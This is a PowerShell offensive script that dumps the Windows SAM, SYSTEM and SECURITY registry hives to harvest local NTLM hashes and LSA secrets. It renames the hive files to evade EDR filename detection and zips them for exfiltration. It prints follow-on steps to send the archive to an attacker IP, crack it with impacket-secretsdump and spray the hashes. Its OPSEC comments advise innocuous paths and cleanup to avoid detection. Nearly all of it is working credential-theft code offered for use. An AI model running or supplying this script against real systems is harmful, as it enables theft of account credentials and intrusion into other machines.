#Requires -Version 5.1
# ATT&CK: T1003.002 - OS Credential Dumping: Security Account Manager
# OPSEC: Triggers 4104 (ScriptBlock logging), 4688 (reg.exe x3), Sysmon 11 (file created
#        for each hive), 4656 (handle requested for SAM key if object access auditing enabled).
#        Requires administrator — token check runs before any disk writes.
#        Use -OutDir with an innocuous path and -Cleanup after exfil.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [string]$OutDir   = "C:\Windows\Temp",
    [switch]$Compress,
    [switch]$Cleanup,
    [string]$OutFile  = "",
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    SAM/SYSTEM/SECURITY hive extraction using reg save LoLBin. No LSASS access required.

.DESCRIPTION
    Copies the SAM, SYSTEM, and SECURITY registry hives to disk using 'reg save' — a signed
    Microsoft LoLBin present on all Windows versions. The hives are renamed to innocuous-sounding
    filenames. With -Compress, the three files are zipped for single-file exfiltration.
    Output is ready for offline cracking with impacket-secretsdump.

    What each hive contains:
      SAM      — local account NTLM hashes (encrypted with SYSKEY)
      SYSTEM   — boot key (SYSKEY) needed to decrypt SAM
      SECURITY — LSA secrets: cached domain credentials, service account passwords, machine hash

.PARAMETER OutDir
    Directory for hive output. Default: C:\Windows\Temp.

.PARAMETER Compress
    Zip all three hives into a single archive before printing the exfil command.

.PARAMETER Cleanup
    Delete individual hive files after completion (after compression if -Compress is set).

.PARAMETER OutFile
    Append execution log to this file.

.EXAMPLE
    .\sam_dump.ps1
    .\sam_dump.ps1 -OutDir C:\Windows\Temp -Compress -Cleanup
    .\sam_dump.ps1 -OutDir C:\ProgramData -Compress -Cleanup -OutFile log.txt

Exfil + crack:
    # After transfer to attacker machine:
    impacket-secretsdump -sam svc_sam.hiv -system svc_sys.hiv -security svc_sec.hiv LOCAL
#>

function Write-Out {
    param([string]$Line, [string]$Color = "White")
    Write-Host $Line -ForegroundColor $Color
    if ($OutFile -ne "") { $Line | Out-File -FilePath $OutFile -Append -Encoding utf8 }
}

# ── Admin check ───────────────────────────────────────────────────────────────
$identity  = [Security.Principal.WindowsIdentity]::GetCurrent()
$principal = [Security.Principal.WindowsPrincipal]$identity
if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Write-Out "[-] Requires administrator privileges." "Red"
    exit 1
}

if (-not (Test-Path $OutDir)) {
    Write-Out "[-] Output directory not found: $OutDir" "Red"
    exit 2
}

Write-Out "[*] SAM dump — reg save method" "Yellow"
Write-Out "    OutDir  : $OutDir" "White"
Write-Out "    Compress: $Compress | Cleanup: $Cleanup" "White"
Write-Out ""

# Innocuous filenames to reduce filename-based EDR detection
$hives = @(
    @{ Key = "SAM";      File = "svc_sam.hiv" },
    @{ Key = "SYSTEM";   File = "svc_sys.hiv" },
    @{ Key = "SECURITY"; File = "svc_sec.hiv" }
)

$paths = @()

# ── reg save ──────────────────────────────────────────────────────────────────
foreach ($h in $hives) {
    $outPath = Join-Path $OutDir $h.File
    Write-Out "[*] Saving HKLM\$($h.Key) → $outPath" "Cyan"

    $result = & reg save "HKLM\$($h.Key)" $outPath /y 2>&1
    if ($LASTEXITCODE -eq 0) {
        $size = (Get-Item $outPath).Length
        Write-Out "[+] $($h.File) saved ($size bytes)" "Green"
        $paths += $outPath
    } else {
        Write-Out "[-] Failed to save $($h.Key): $result" "Red"
    }
}

if ($paths.Count -eq 0) {
    Write-Out "[-] No hives saved — aborting." "Red"
    exit 1
}

# ── Compress ──────────────────────────────────────────────────────────────────
$archivePath = ""
if ($Compress -and $paths.Count -gt 0) {
    $archivePath = Join-Path $OutDir "svc_backup.zip"
    Write-Out "[*] Compressing hives → $archivePath" "Cyan"
    try {
        Compress-Archive -Path $paths -DestinationPath $archivePath -Force
        $zipSize = (Get-Item $archivePath).Length
        Write-Out "[+] Archive: $archivePath ($zipSize bytes)" "Green"
    } catch {
        Write-Out "[-] Compression failed: $($_.Exception.Message)" "Red"
    }
}

# ── Cleanup ───────────────────────────────────────────────────────────────────
if ($Cleanup) {
    foreach ($p in $paths) {
        Remove-Item $p -Force -ErrorAction SilentlyContinue
        Write-Out "[+] Removed: $p" "Green"
    }
}

# ── Exfil + crack instructions ────────────────────────────────────────────────
Write-Out ""
Write-Out "[*] Next steps:" "Yellow"

$exfilTarget = if ($archivePath -ne "") { $archivePath } else { $paths -join ", " }
Write-Out "    1. Exfil: .\certutil_exfil.ps1 -File `"$exfilTarget`" -ReceiverIp <ip> -Port <port> -Cleanup" "White"
Write-Out "    2. Crack (impacket):" "White"

$samPath = Join-Path "." "svc_sam.hiv"
$sysPath = Join-Path "." "svc_sys.hiv"
$secPath = Join-Path "." "svc_sec.hiv"
Write-Out "       impacket-secretsdump -sam $samPath -system $sysPath -security $secPath LOCAL" "White"
Write-Out "    3. Spray hashes: .\local_admin_spray.ps1 -User <user> -Password <hash>" "White"
Write-Out ""
Write-Out "[*] Done." "Yellow"
